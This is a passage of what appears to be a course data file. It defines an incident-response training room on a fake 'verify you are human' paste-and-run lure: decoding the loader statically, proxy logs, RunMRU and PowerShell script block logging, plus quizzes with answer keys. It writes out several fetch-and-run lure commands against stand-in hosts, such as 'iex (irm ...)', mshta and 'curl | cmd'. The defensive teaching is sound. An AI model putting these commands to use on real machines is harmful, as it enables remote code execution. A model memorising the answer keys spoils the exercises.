/**
 * Learning Rooms -- Batch 57
 *
 * Rooms in this batch:
 *  1. paste-trap -- The Paste Trap: A Fake Human Check, Decoded on the Bench
 *
 * A case on the analysis workstation (src/lib/machine): MedCore's front-desk PC WS-RECEP-07
 * (image "paste-trap", src/lib/missions/machines/pasteTrap.ts). The evidence is the saved lure page
 * and its obfuscated loader (authored for this course, inert), the site's Squid proxy log, the
 * user's NTUSER.DAT and the Sysmon and PowerShell/Operational channels. Tools: js-beautify, decode
 * (a CyberChef-style recipe runner), RegRipper (rip -p runmru / typedpaths), chainsaw, EvtxECmd,
 * evtx_dump, and grep/sed/base64. The learner types what the evidence shows; the server grades it
 * (missions in src/lib/missions/rooms/pasteTrap.ts).
 *
 * LOG RULES: every artefact in the image is in its native format; readings use another site
 * (Tandartspraktijk Kade, PC KADE-BALIE1, fictional) and other names for their examples.
 */
import { PASTE_TRAP_M1, PASTE_TRAP_M2, PASTE_TRAP_M3, PASTE_TRAP_M4, PASTE_TRAP_M5 } from "@/lib/missions/rooms/pasteTrap";

export const roomsBatch57 = [
  {
    id: "paste-trap",
    title: "The Paste Trap: A Fake Human Check, Decoded on the Bench",
    description: "Work a fake \"verify you are human\" case end to end on an analysis workstation: find the script injected into a supplier's page, peel its string array, hex escapes, Base64 and charCode arithmetic by hand with js-beautify and a decode recipe, prove the pasted command and its minute from RunMRU with RegRipper, and read the hidden PowerShell stages from script block logging.",
    difficulty: "advanced" as const,
    category: "Incident Response",
    estimatedMinutes: 110,
    xp: 555,
    icon: "📋",
    prerequisites: ["commodity-initial-access", "hostile-javascript-analysis", "quiet-installer"],
    tasks: [
      {
        type: "reading" as const,
        id: "paste-trap-r1",
        heading: "The Case Letter",
        content: `**What this room is.** An investigation of a paste-and-run lure, a fake "verify you are human" check that makes the user run the attacker's command, worked from the lure itself and from the host's own records on an analysis workstation.
By the end you will be able to take a saved lure page, decode its script layer by layer without running it, and prove from the registry, Sysmon, PowerShell's script block log and the proxy exactly what the user ran, when, and what it left behind.

**From:** Joost Hendriks, SOC Lead, MedCore Regional Hospital Network
**To:** you
**Case:** IR-2611-0412, WS-RECEP-07

Good morning. A short one on paper, and I want it done properly, because it will happen again.

**The host.** WS-RECEP-07 is the front-desk PC at Polikliniek Oost, used by Sanne Visser (MEDCORE\\s.visser) to book appointments, read the shared mailbox and order supplies. Windows 10 22H2, SentinelOne, Sysmon, and PowerShell script block logging by GPO, like every clinic PC.

**What we know.**
- Monday 23 November, a little after 10:10 on the clinic clock: Sanne opened the supplier shop she orders gloves from, from her bookmark. A box appeared: "Verify you are human". She ticked it, and it told her to press Windows + R, then Ctrl + V, then Enter. She did. "A black window flashed and the page still asked me to verify."
- 10:24 local: she called the service desk, who called us. At 10:31 local we isolated the PC with SentinelOne.
- 10:40 local: she logged off; at 10:46 the on-site technician ran KAPE from the IR stick (event logs and her user hive).
- 11:24 local: our TI sandbox saved the supplier page and every script it loads. The page still serves them.

**What I need from you, in this order.**
1. The site, the script that does not belong on it, and who else on our network met it.
2. The exact command the script put on her clipboard. Decoded from the script, not guessed from the logs.
3. Proof from her own registry of what she ran from the Run box, and the minute, then the URL it fetched.
4. The process chain, what PowerShell actually ran (script block logging has all of it), and what the thing it left behind calls.
5. ATT&CK, and a finding for the incident review.

**The evidence** is mounted read-only at /cases/paste-trap. Start with README.txt. In short:
- lure/: the page and every script it loads, as the sandbox saved them, with wget.log.
- proxy/: the site's Squid log, every client, 08:00 to 11:00 local.
- WS-RECEP-07/: her NTUSER.DAT, and the Sysmon and PowerShell/Operational event logs.

**Time.** The clinic runs Europe/Amsterdam: UTC+1 in November. Event logs and registry times are UTC; the proxy writes local time with +0100. Answer in UTC.

**Rules of the house.** Nothing on the bench runs JavaScript or PowerShell, and nothing should: we read, format and decode. Scratch files go to /tmp. Do not browse to any address you find.`,
      },
      {
        type: "reading" as const,
        id: "paste-trap-r2",
        heading: "Your Tools, Part 1: Paste Lures, the Proxy Log, and Peeling a Loader by Hand",
        content: `**What this reading covers.** How a fake human-check lure works and where its traces are, how to find an injected script in a page and in a Squid proxy log, and how to remove each layer of a JavaScript obfuscator on a workstation (string arrays with rotation, hex escapes, Base64, charCode arithmetic, XOR, decoy branches) with js-beautify and a decode recipe, without ever running the code.
After it you will be able to turn an obfuscated loader into the exact string it writes, and prove which of its branches a given victim received. The examples use another site, Tandartspraktijk Kade (a fictional dental practice), PC KADE-BALIE1, and other names.

### The lure: a human check that asks you to run something

A **paste-and-run lure** (reported as ClickFix, ClearFake and FileFix, among other names, from 2024 on) is a fake verification or error box drawn by JavaScript on a page the victim already trusts. Its steps:
1. **Copy.** A click on the box (the checkbox, a "Fix it" button) runs \`navigator.clipboard.writeText(cmd)\`. Firefox and Safari only let a page write the clipboard during a user action, Chromium browsers allow it from a focused page, and the older \`document.execCommand('copy')\` needs a click everywhere. Lures put the copy behind a click anyway, so it works in every browser and the user does not notice the clipboard changing.
2. **Instruct.** The box tells the user to press **Windows + R** (the Run dialog), **Ctrl + V**, **Enter**. Variants send the user to **Windows + X, then I** (Terminal or PowerShell), to File Explorer's **address bar** (the FileFix variant), or to Terminal on a Mac.
3. **Run.** Windows runs whatever was pasted, as the user, with no download and no file opened.

Think of a shop assistant who hands you a sealed form and says "read this aloud to the cashier". You never wrote it, never read it, and the cashier obeys because it came from your mouth.

Why it beats the controls that stop most malware: nothing is downloaded by the browser, so there is no Mark of the Web, no SmartScreen check and no "file from the internet" warning; Office macro policies are irrelevant; the command runs with the user's own rights, from a trusted parent. The pasted text itself is built to look harmless in the Run box, which holds about 260 characters: a short command, then \`#\` and a comment ("I am not a robot", "Verification ID 4812") so the visible tail reads like part of the check.

| What the lure puts on the clipboard | Process you will see | What it fetches |
|---|---|---|
| \`powershell -w hidden -c "iex (irm 'https://...')"\` | powershell.exe, parent explorer.exe | a script (text), run in memory |
| \`mshta https://.../x.hta\` | mshta.exe, parent explorer.exe | an HTML application with script |
| \`cmd /c curl -s https://.../a \\| cmd\` | cmd.exe, then curl.exe | a batch script |
| \`msiexec /q /i https://.../p.msi\` | msiexec.exe | an installer package |

**Where it is delivered from.** Mostly from **compromised legitimate sites**: one \`<script src>\` added to the theme or a plugin of a WordPress shop, a club, a supplier. Also from malvertising, from HTML email attachments, and from fake "fix this error" pages. The injected loader usually filters its visitors: Windows only, one showing per browser (a \`localStorage\` flag or a cookie), sometimes by country or by referrer. That is why the site owner, testing from a Mac, sees nothing.

### Finding the injected script in a page

Read every \`<script src>\` and ask four questions:
- **Host.** Does the site load anything else from that host? Scripts from \`/wp-includes/\`, \`/wp-content/plugins/\` and the site's own CDN belong to it; a host that appears once, for one script, does not.
- **Version tag.** WordPress enqueues files with \`?ver=x.y.z\` and an \`id="handle-js"\`. An injected tag often copies the \`-js\` id but has no version, or a version no plugin has.
- **Place.** Injections are usually added to the very start of \`<head>\` or the very end of \`<body>\`, after everything else, often \`async\`.
- **Partner code.** Real third-party tags come with their own setup (Google's gtag.js with the inline \`gtag('config', ...)\` block and a measurement ID). A loader with no configuration has no business reason to be there.

\`\`\`
$ grep -n '<script' index.html | cut -c1-110
9:<script src="https://kade-tandarts.example/wp-includes/js/jquery/jquery.min.js?ver=3.7.1" id="jquery-core-js">
14:<script async src="https://www.googletagmanager.com/gtag/js?id=G-K4D3T2N8P1"></script>
51:<script src="https://cdn.formcheck.example/r/fc.js" id="fc-main-js" async></script>
\`\`\`

### The proxy log: Squid, logformat combined

Squid's predefined **combined** format is:

\`\`\`
logformat combined %>a %[ui %[un [%tl] "%rm %ru HTTP/%rv" %>Hs %<st "%{Referer}>h" "%{User-Agent}>h" %Ss:%Sh
\`\`\`

| Field | Example | Meaning |
|---|---|---|
| %>a | 10.40.2.17 | the client address (in intercept mode, the PC itself) |
| %[ui | - | the ident (RFC 931) user, almost always "-" |
| %[un | - | the authenticated user, "-" with no proxy authentication |
| [%tl] | [16/Oct/2026:14:02:11 +0200] | **local** time of the proxy, with its offset |
| "%rm %ru HTTP/%rv" | "GET https://cdn.formcheck.example/r/fc.js HTTP/1.1" | method, full URL, version |
| %>Hs %<st | 200 9311 | status sent to the client, bytes sent |
| Referer, User-Agent | "https://kade-tandarts.example/" "Mozilla/5.0 ..." | the page that asked, and the program |
| %Ss:%Sh | TCP_MISS:ORIGINAL_DST | cache result and how Squid reached the server |

Points that decide a case:
- **Intercept with SslBump.** A transparent proxy gets no CONNECT from the browser, so it fakes one from the TCP destination: \`CONNECT 203.0.113.5:443\`, an IP and a port only. It logs that line, with 0 bytes and \`NONE_NONE:HIER_NONE\`, as soon as it has decided what to do with the connection, so it appears **before** the requests the connection carries. **Spliced** traffic (health portals, banking, Microsoft 365) is never decrypted: at the end it gets a second line, \`CONNECT host:443\` named from the TLS SNI, with \`TCP_TUNNEL\` and the bytes, written when the tunnel **closes**, and no URL. **Bumped** traffic is decrypted, so every request has its own line with the full \`https://\` URL. In intercept mode Squid sends traffic to the IP the PC was connecting to, so the hierarchy reads \`ORIGINAL_DST\` instead of \`HIER_DIRECT\`.
- **Referer on cross-site requests is only the origin.** Browsers default to strict-origin-when-cross-origin: a script on another host is requested with \`Referer: https://site/\`, not the full page URL. Same-site requests carry the full URL.
- **User-Agent names the program.** A Chromium Edge ends in \`Edg/142.0.0.0\`; Chrome does not. Windows PowerShell 5.1's Invoke-WebRequest and Invoke-RestMethod send \`Mozilla/5.0 (Windows NT; Windows NT 10.0; nl-NL) WindowsPowerShell/5.1.x\`, with the culture in the middle. curl says \`curl/8.x\`.
- **The time is local.** Convert before you compare with Sysmon or the registry.

\`\`\`
$ grep 10.40.2.17 access.log | grep -E 'formcheck|PowerShell' | cut -d' ' -f4,6,7,9
[16/Oct/2026:14:02:11 "GET https://cdn.formcheck.example/r/fc.js 200
[16/Oct/2026:14:02:12 "GET https://cdn.formcheck.example/r/p?s=1 200
[16/Oct/2026:14:02:58 "GET https://cdn.formcheck.example/r/p?s=2 200
\`\`\`

### Why you never run the loader

Running the script in a browser or node "to see what it does" talks to the attacker (it reports the visit), may hand you a different branch than the victim got (it checks the browser, the OS and a flag it set), and runs code you do not understand on your machine. A workstation analysis is **static**: format it, decode its data, compute what each function returns, and confirm against the victim's evidence.

### The layers, and the tool for each

| Layer | What it looks like | Workstation step | CyberChef equivalent |
|---|---|---|---|
| Minified to one line | everything on line 1 | \`js-beautify file.js\` | JavaScript Beautify |
| Hex and Unicode escapes | \`'\\x75\\x73\\x65\\x72'\` | \`js-beautify -x\`, or \`decode unescape\` | Unescape string |
| String array, rotated | \`var _0x5a=[...]\` and a \`push(shift())\` loop | arithmetic (below) | none: compute it |
| Accessor with offset | \`_0x3f=function(i){i=i-0x10;...}\` | subtract the offset | none |
| Base64 | \`atob('MTE0...')\` | \`decode from-base64\` or \`base64 -d\` | From Base64 |
| charCode arithmetic | \`String.fromCharCode(x - 0xc)\` | \`decode 'charcode -12'\` | From Charcode, then SUB |
| XOR | \`c ^ 0x5a\`, \`-bxor $k\` | \`decode 'xor 0x5a'\` | XOR |
| Decoy branches, environment checks | \`a ? f(X, 9) : f(Y, 4)\` | resolve the condition's strings, check the victim | none |

**js-beautify** prints with its defaults (four spaces, \`) {\` on one line, \`function(a)\` with no space, one statement per line, arrays and arguments kept on one line). It never decodes unless asked: \`-x\` (\`--unescape-strings\`) turns printable \`\\xNN\` escapes back into characters. \`-o /tmp/clean.js\` saves the result.

**decode** runs a recipe left to right over bytes, like CyberChef: \`decode 'from-base64 | charcode -12' BLOB\`, or at the end of a pipe. \`charcode\` takes an optional base (10 or 16) and a number to add first (\`-12\`, \`+3\`, \`-0x1f\`); \`xor\` takes \`0x5a\`, a decimal byte, or a text key. If the result is not text it prints hex bytes and says so: a wrong offset or key, or another layer to peel.

### Undoing a rotated string array

Obfuscators move every string into one array, then hide the order twice:

\`\`\`
var _0x5a = ['\\x73\\x72\\x63', ...];                  // L strings, as written
(function(a, n) { var f = function(c) { while (--c) { a['push'](a['shift']()); } }; f(++n); }(_0x5a, 0x2f));
var _0x3f = function(i) { i = i - 0x10; return _0x5a[i]; };
\`\`\`

- The IIFE calls \`f(n + 1)\`, and \`while (--c)\` runs **n** times: the array is rotated **left n times** before anything reads it. Rotating L items left L times changes nothing, so only **R = n mod L** matters.
- After rotation, rotated[i] = written[(i + R) mod L].
- The accessor subtracts its offset first. So \`_0x3f(x)\` returns **written[((x - offset) + R) mod L]**: in a numbered listing (starting at 1), line ((x - offset + R) mod L) + 1.

With 12 strings, n = 0x2f (47) and offset 0x10: R = 47 mod 12 = 11, and \`_0x3f(0x15)\` reads written index (5 + 11) mod 12 = 4, line 5. List the array one string per line, numbered, and the rest is arithmetic:

\`\`\`
$ js-beautify -x fc.js | sed -n 2p | grep -o "'[^']*'" | cat -n | sed -n 5p
     5	'Firefox/'
\`\`\`

A common mistake is to apply the offset and forget the rotation (you read the string R places too early), or the reverse. Check yourself with a call whose answer is obvious from context: \`navigator[_0x3f(x)]\` must be a navigator property.

### Charcode arithmetic and decoy branches

\`\`\`
function _0x9c(b, k) { var p = atob(b)['split'](','), s = ''; for (...) s += String['fromCharCode'](parseInt(p[i], 0xa) - k); return s; }
var cmd = isFirefox ? _0x9c(_0x3f(0x1a), 0x4) : _0x9c(_0x3f(0x19), 0xc);
\`\`\`

Each blob is Base64 of comma-separated numbers, and each number is a character code plus k. Decode the blob with the k of **its own** branch: with the other k you get bytes that are not text, and decode says so. Then decide which branch the victim got from the condition's strings and the victim's evidence (here, the User-Agent in the proxy log), never from which blob comes first.

\`\`\`
$ js-beautify -x fc.js | sed -n 2p | grep -o "'[^']*'" | sed -n 9p | tr -d "'" | decode 'from-base64 | charcode -12'
powershell -w h -c "iex (irm 'https://cfg.formcheck.example/s')" # OK
\`\`\`

### Why this matters in an investigation

- **The question it answers:** which page served the fake check, what was the user told to paste, and what did that fetch?
- **Where it shows in evidence:** the injected script in the page source, and the Squid combined log lines (client, time, request URL, status, bytes, user agent) for the page and the next stage.
- **What you do next:** decode the loader statically, take out the next-stage URL, and search the proxy log for every other client that fetched it.
- **Classic pitfall:** running the loader to see what it does, or trusting the first decoded branch when a decoy branch hides the real one.`,
        image: {
          src: "/lesson-images/paste-lure/paste-lure-layers.svg",
          alt: "Left: a supplier page in a browser with a fake 'Verify you are human' box over it; a click copies a command to the clipboard, and three key caps show Windows + R, Ctrl + V, Enter leading to powershell.exe started by explorer.exe. Right: the loader script peeled as a stack of five layers from top to bottom, each with the workstation command that removes it: minified code (js-beautify), hex escapes (js-beautify -x or decode unescape), a rotated string array (written index equals x minus offset plus R, mod L), Base64 (decode from-base64), and charCode arithmetic (decode charcode minus k), ending in the plain command text. A side note says the decoy branch is chosen from the User-Agent in the proxy log.",
          caption: "The lure's path to the Run box, and the loader peeled one layer at a time without running it.",
          credit: "Figure authored for this course.",
        },
        checkpoint: {
          question: "A loader's ternary is `isFirefox ? f(A, 0x1b) : f(B, 0x13)`. You decode blob A with `decode 'from-base64 | charcode -19'` and get hex bytes and a 'not text' note. What is the most likely reason?",
          options: [
            "Blob A is encrypted with a key that is not in the script",
            "Blob A belongs to the 0x1b branch, so its offset is 27, not 19",
            "decode cannot read Base64 that was hex-escaped in the source",
            "charcode needs base 16 because the script writes 0x1b",
          ],
          answer: 1,
          explanation: "Each blob is decoded with its own branch's offset: A goes with 0x1b (27), so subtracting 19 leaves every code 8 too high and the bytes are not text. Nothing suggests encryption: the decoder function in the script is all the key there is. Hex escapes were already removed by -x or unescape before you copied the blob. The base option is about how the numbers inside the blob are written (decimal here, parseInt with 0xa), not about how the script writes its offset.",
        },
      },
      {
        type: "question" as const,
        id: "paste-trap-q1",
        question: "At KADE-BALIE1, a loader has a string array of 12 entries, a rotation IIFE called with `0x2f`, and an accessor that does `i = i - 0x10`. Which line of the numbered listing of the array AS WRITTEN (`cat -n`, starting at 1) does `_0x3f(0x17)` return?",
        options: ["Line 7", "Line 8", "Line 6", "Line 12"],
        answer: 0,
        explanation: "Offset first: 0x17 - 0x10 = 7. The array was rotated left 0x2f = 47 times, which is 47 mod 12 = 11 places, so rotated index 7 is written index (7 + 11) mod 12 = 6, and a listing that starts at 1 shows it on line 7. Line 8 is written index 7, which forgets the rotation. Line 6 is written index 5 (an off-by-one on top of the arithmetic). Line 12 is written index 11, the rotation count used as an index.",
        xp: 30,
      },
      {
        type: "matching" as const,
        id: "paste-trap-mt1",
        heading: "One Layer, One Step",
        instructions: "Match what you see in a loader to the workstation step that removes it.",
        pairs: [
          { id: "a", left: "Everything on one 9,000-character line", right: "js-beautify file.js" },
          { id: "b", left: "'\\x63\\x6c\\x69\\x63\\x6b' in a string literal", right: "js-beautify -x, or decode unescape" },
          { id: "c", left: "atob('MTQzLDE0Miw...')", right: "decode from-base64" },
          { id: "d", left: "String.fromCharCode(parseInt(p[i], 0xa) - 0x1b)", right: "decode 'charcode -27'" },
          { id: "e", left: "[char]($_ -bxor 0x5c) over a byte array", right: "decode 'xor 0x5c'" },
          { id: "f", left: "a push(shift()) loop run 0x1f4 times over the array", right: "arithmetic: written index = (i - offset + n mod L) mod L" },
          { id: "g", left: "ua.indexOf(_0x1c7e(0x0b)) !== -1 ? f(A, 0x1b) : f(B, 0x13)", right: "resolve the strings, then check the victim's User-Agent" },
        ],
        explanation: "Each layer has its own inverse. Formatting only adds whitespace; -x or unescape turns printable escapes back into characters; Base64 and XOR have direct recipe steps; charCode arithmetic is From Charcode with the offset subtracted (0x1b is 27). A rotated array is not decoded, it is computed: the rotation count modulo the length, and the accessor's offset. A branch is decided by evidence about the victim, never by the order the blobs appear in.",
        xp: 40,
      },
      PASTE_TRAP_M1,
      PASTE_TRAP_M2,
      {
        type: "reading" as const,
        id: "paste-trap-r3",
        heading: "Your Tools, Part 2: RunMRU and TypedPaths with RegRipper, and PowerShell Script Block Logging",
        content: `**What this reading covers.** The two host artifacts that survive a paste-and-run lure when the clipboard does not: the user's registry hive (RunMRU for the Run box, TypedPaths for Explorer's address bar) read offline with RegRipper, and PowerShell's script block log (event 4104), which records every layer of a PowerShell payload after it was decoded. It also covers what Sysmon shows for a process started from the Run box.
After it you will be able to state, with a timestamp, what a user ran from Win+R, read every 4104 block a session produced, and tie them to one process. The examples use KADE-BALIE1 and other names.

### NTUSER.DAT: the user's hive

Each user's settings live in **NTUSER.DAT** in the profile folder (\`C:\\Users\\<name>\\NTUSER.DAT\`), loaded at logon as \`HKEY_USERS\\<SID>\` and seen by the user as **HKCU**. Every key carries a **LastWrite** time (UTC, 100-nanosecond precision): the last time any value under it changed. Values have no time of their own.

Collecting it:
- While the user is logged on the file is locked: collect with a raw-copy tool such as **KAPE** (target \`RegistryHivesUser\` takes NTUSER.DAT and UsrClass.dat with their logs).
- Recent changes may sit only in the transaction logs (\`NTUSER.DAT.LOG1\`, \`.LOG2\`) of a hive that was in use: the hive is **dirty**. RegRipper says so itself: it "does NOT automatically process Registry transaction logs". Replay them first (Eric Zimmerman's rla.exe, or yarp with registryFlush.py), or collect after the user logs off, when Windows flushes and unloads the hive.

### RunMRU: what was typed into Win+R

\`HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\`

| Value | Holds |
|---|---|
| a, b, c ... z | one command each, as typed or pasted, with \`\\1\` appended by Explorer |
| MRUList | the letters in order of use, **most recent first** |

- Letters are handed out when a **new** command is first run; running an old one again moves its letter to the front of MRUList. So the letter says nothing about time; MRUList does.
- The key's **LastWrite** is when MRUList last changed: the time the **first** letter of MRUList was run. For any other entry you only know it was earlier.
- Only the **Run dialog** writes here. A command typed in cmd.exe or PowerShell, a double-click, or a path typed in File Explorer does not.
- Explorer adds the entry only once the program has **started**: a command that fails to launch leaves nothing, so the LastWrite falls a moment after the process start Sysmon records, usually within the same second.
- The trailing \`\\1\` is Explorer's own marker, not part of the command.

On a live host: \`reg query HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\`. Offline, with RegRipper.

### TypedPaths: Explorer's address bar

\`HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\TypedPaths\` keeps what was typed or pasted into File Explorer's address bar: values \`url1\` (most recent), \`url2\` ... and a LastWrite for the newest. It matters for the **FileFix** variant of the lure, which tells the user to paste into Explorer's address bar (or the address bar of a browser's file upload dialog) instead of Win+R: then look for the command here, not in RunMRU. A lure investigation reads both.

### RegRipper: rip -r HIVE -p PLUGIN

RegRipper 3.0 (\`rip.pl\`, packaged as \`rip\` or \`regripper\`) parses a hive file offline with one plugin (\`-p\`) or a profile (\`-f\`, \`-a\`). \`rip -l\` lists plugins with their version and hive type. With \`-p\`, rip.pl prints nothing of its own: everything comes from the plugin, and its "Launching ..." line goes to stderr. The two plugins here print, line for line:

\`\`\`
$ rip -r NTUSER.DAT -p runmru
Launching runmru v.20200525                     <- stderr
runmru v.20200525
(NTUSER.DAT) Gets contents of user's RunMRU key
                                                <- blank: the banner ends with a newline
RunMru
Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU
LastWrite Time 2026-10-16 12:03:12Z           <- UTC, seconds
MRUList = bca
a   mspaint\\1                                   <- value name, three spaces, data
b   powershell -w h -c "iex (irm 'https://cfg.formcheck.example/s')" # OK\\1
c   \\\\KADE-NAS\\scans\\1

$ rip -r NTUSER.DAT -p typedpaths
...
Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\TypedPaths
LastWrite Time 2026-10-14 08:40:55Z

url1     \\\\KADE-NAS\\scans
url2     C:\\Users\\j.mol\\Documents
\`\`\`

Values are printed in **alphabetical** order (a, b, c), so read MRUList for the order of use. In this example MRUList is \`bca\`: b is the most recent, run at the LastWrite time, 12:03:12 UTC. If a key is missing the plugin says \`... not found.\`; if it is empty, \`... has no values.\`

### Sysmon for a Run-box launch

The Run dialog belongs to Explorer, so a process started from it has **ParentImage explorer.exe**, the user's own token, Medium integrity. Explorer resolves the name it was given (through App Paths and PATH) and starts the program with its full path, so the **CommandLine** Sysmon records begins with the quoted full path, \`"C:\\WINDOWS\\system32\\WindowsPowerShell\\v1.0\\PowerShell.exe" -w hidden ...\`, while RunMRU keeps the text exactly as pasted. A console program gets a **conhost.exe** child even when its window is hidden. \`-w hidden\` (\`-WindowStyle Hidden\`) alone is not malicious: logon scripts and IT tasks use it too. explorer.exe as the parent, a hidden window and a URL together are the lure's signature.

### PowerShell script block logging: event 4104

**Turn on PowerShell Script Block Logging** (Group Policy: Administrative Templates > Windows Components > Windows PowerShell; registry \`HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging\`, \`EnableScriptBlockLogging = 1\`) makes PowerShell write every script block **as it compiles it** to Microsoft-Windows-PowerShell/Operational (PowerShell 7 writes to PowerShellCore/Operational).

| Field | Meaning |
|---|---|
| ScriptBlockText | the code, as PowerShell is about to run it |
| ScriptBlockId | one GUID per block |
| MessageNumber / MessageTotal | a long block is split across several events: join them by ScriptBlockId, in MessageNumber order |
| Path | the script file, or empty for code from -Command, Invoke-Expression or \`[scriptblock]::Create\` |
| Execution ProcessID (System) | the powershell.exe that compiled it: the pivot to Sysmon |

The point for an analyst: **every layer that PowerShell compiles is logged separately, already decoded.** A pasted \`iex (irm URL)\` is one block. The text it downloads is a second block. If that text decodes a payload and runs it through \`[scriptblock]::Create\` or \`Invoke-Expression\`, the decoded payload is a third block. Base64, XOR, compression and string tricks stop at the 4104 log, because PowerShell has to undo them before it can run anything.

**Levels.** With the policy on, blocks are logged at **Verbose (5)**. PowerShell also checks each block against a built-in list of suspicious strings (\`FromBase64String\`, \`GetProcAddress\`, \`CreateType\` and dozens more) and logs a match at **Warning (3)**, **even when the policy is not configured**. So on a host without the policy, the obfuscated loader often still shows up.

Around a session you also see 40961 and 40962 (the console starting and ready), and 53504 (the IPC listener with the process ID). Limits worth knowing: PowerShell 2.0 (if it is still installed) logs nothing; code compiled with Add-Type runs as .NET and is logged only as the C# text it compiled from; and what a program downloaded by PowerShell does afterwards is outside PowerShell altogether: back to Sysmon.

\`\`\`
$ chainsaw search -q -t 'Event.System.EventID: =4104' Logs/ | grep -E 'Level|ProcessID|Path:'
      ProcessID: 5120
    Level: 5
    Path: ""
      ProcessID: 5120
    Level: 3
    Path: ""
\`\`\`

You can still check a decoding yourself: take the Base64 from the Warning block, run it through \`decode 'from-base64 | xor KEY'\`, and it must equal the next block byte for byte. When it does, the log and your analysis agree.

| Question | Where |
|---|---|
| What exactly was pasted into Win+R, and when | RunMRU (rip -p runmru): the first letter of MRUList, at the key's LastWrite |
| What was pasted into Explorer's address bar | TypedPaths (rip -p typedpaths) |
| Which process it started, its parent, its children | Sysmon 1, by ProcessGuid |
| What PowerShell ran, every layer, decoded | PowerShell/Operational 4104, by Execution ProcessID |
| What was fetched, by which program, from where | proxy log (URL, User-Agent), Sysmon 22 and 3 |
| What it left to survive a reboot | Sysmon 13 (Run keys), Sysmon 11 (files), the hive's Run key |

### Mapping a paste lure to ATT&CK (v19)

Map each behavior to the most specific ID the evidence supports:

| Behavior at KADE-BALIE1 | ID | Name |
|---|---|---|
| The user pasted and ran the page's command | T1204.004 | User Execution: Malicious Copy and Paste (not T1204.002, Malicious File: nothing was opened) |
| powershell.exe ran the stages | T1059.001 | Command and Scripting Interpreter: PowerShell |
| Whole scripts hidden in layers (string array, Base64, charCode, XOR) | T1027 | Obfuscated Files or Information. T1027.010, Command Obfuscation, is for a disguised command line; T1140, Deobfuscate/Decode, is the code undoing its own layers at run time |
| A value under HKCU\\...\\CurrentVersion\\Run | T1547.001 | Boot or Logon Autostart Execution: Registry Run Keys / Startup Folder |
| The compromised site served the loader | T1189 | Drive-by Compromise (the delivery, not the execution) |

### Why this matters in an investigation

- **The question it answers:** did the user really run the pasted command, and what did PowerShell actually execute?
- **Where it shows in evidence:** RunMRU and TypedPaths in NTUSER.DAT read with RegRipper, Sysmon 1 with explorer.exe as the parent, and 4104 ScriptBlockText.
- **What you do next:** match the 4104 text to the decoded loader, then put the run, the fetch and the follow-on processes on one timeline.
- **Classic pitfall:** expecting a time on every RunMRU entry. The key's LastWrite time dates only the most recent change, so other entries need other evidence for their time.`,
        image: {
          src: "/lesson-images/paste-lure/runmru-4104-evidence.svg",
          alt: "A timeline of one paste on host KADE-BALIE1 with four evidence lanes. Registry lane: the RunMRU key with values a, b, c, MRUList 'bca' and LastWrite 12:03:12Z, an arrow from MRUList's first letter b to the LastWrite. Sysmon lane: explorer.exe starting the pasted program with its full path, then conhost.exe and a downloaded program. PowerShell lane: three stacked 4104 events from the same process ID, block 1 the pasted command at Level 5, block 2 the Base64 and XOR loader at Level 3 Warning, block 3 the decoded payload at Level 5, with a note that decoding block 2 must equal block 3. Proxy lane: the fetches with a WindowsPowerShell user agent, in local time plus two hours. A footer converts all lanes to one UTC minute.",
          caption: "One paste, four records: the registry keeps the text, Sysmon the chain, 4104 every decoded layer, the proxy the fetches.",
          credit: "Figure authored for this course.",
        },
        checkpoint: {
          question: "RunMRU on a PC shows `MRUList = dab` and `LastWrite Time 2026-10-16 09:41:07Z`. Value a is a pasted PowerShell command, d is `notepad\\1`. What can you say about when the PowerShell command was run?",
          options: [
            "At 09:41:07 UTC, because a is the first letter of the alphabet",
            "Before 09:41:07 UTC; the LastWrite dates notepad, the first letter in MRUList",
            "At 09:41:07 local time; RegRipper prints the PC's clock",
            "Nothing: RunMRU keeps no order",
          ],
          answer: 1,
          explanation: "MRUList is the order of use, most recent first: d (notepad) was run last, at the LastWrite time, and a was run at some time before it. The letters only record the order in which new commands were first added. RegRipper prints LastWrite in UTC (it ends in Z). MRUList is exactly the order the key keeps: for a's own time, look at Sysmon 1 for the process it started.",
        },
      },
      {
        type: "question" as const,
        id: "paste-trap-q2",
        question: "On KADE-BALIE1, PowerShell PID 5120 wrote three 4104 events within one second: an `iex (irm ...)` block (Level 5), a block with `[Convert]::FromBase64String` and `-bxor` (Level 3), and a block that downloads a file and sets a Run value (Level 5). Script block logging is enabled by GPO. What explains the three blocks and the Warning level?",
        options: [
          "Each layer PowerShell compiled is its own block (command, loader, decoded payload); the loader holds FromBase64String, so it is raised to Warning",
          "The second block failed when it ran, and Level 3 is how PowerShell records a script block that threw an error",
          "Only the last block ran; the first two are PowerShell parsing the command line before it executes anything",
          "The third block is the analyst's own decoding on the workstation, written to the log when the case was opened",
        ],
        answer: 0,
        explanation: "Each compiled layer is its own 4104: the -Command text, the text Invoke-Expression ran, and the text [scriptblock]::Create was given, already decoded. Level 3 is PowerShell's automatic Warning for blocks containing listed strings such as FromBase64String, not an error (errors are not 4104 levels). All three blocks ran in that order: the third exists only because the second decoded it. Nothing an analyst does on a workstation writes to the host's event log.",
        xp: 30,
      },
      PASTE_TRAP_M3,
      PASTE_TRAP_M4,
      PASTE_TRAP_M5,
      {
        type: "ordering" as const,
        id: "paste-trap-o1",
        heading: "Rebuild the Morning",
        instructions: "Put WS-RECEP-07's Monday in the order it happened (UTC).",
        items: [
          { id: "e", text: "PowerShell 4104 logs the XOR loader at Warning level" },
          { id: "b", text: "Edge loads cm-loader.js from static.cartmetrics.example and the overlay reports shown" },
          { id: "g", text: "EdgeUpdateHelper.exe runs cmd /c systeminfo and uploads the result" },
          { id: "a", text: "WS-MED-045 loads the same page and script in Chrome; nothing is copied" },
          { id: "d", text: "explorer.exe starts PowerShell with -w hidden; RunMRU's LastWrite is set" },
          { id: "h", text: "SentinelOne isolates the PC; the helper's DNS queries start to fail" },
          { id: "c", text: "The checkbox click reports copied" },
          { id: "f", text: "Sysmon 13: the Run value EdgeUpdateHelper is set" },
        ],
        correct_order: ["a", "b", "c", "d", "e", "f", "g", "h"],
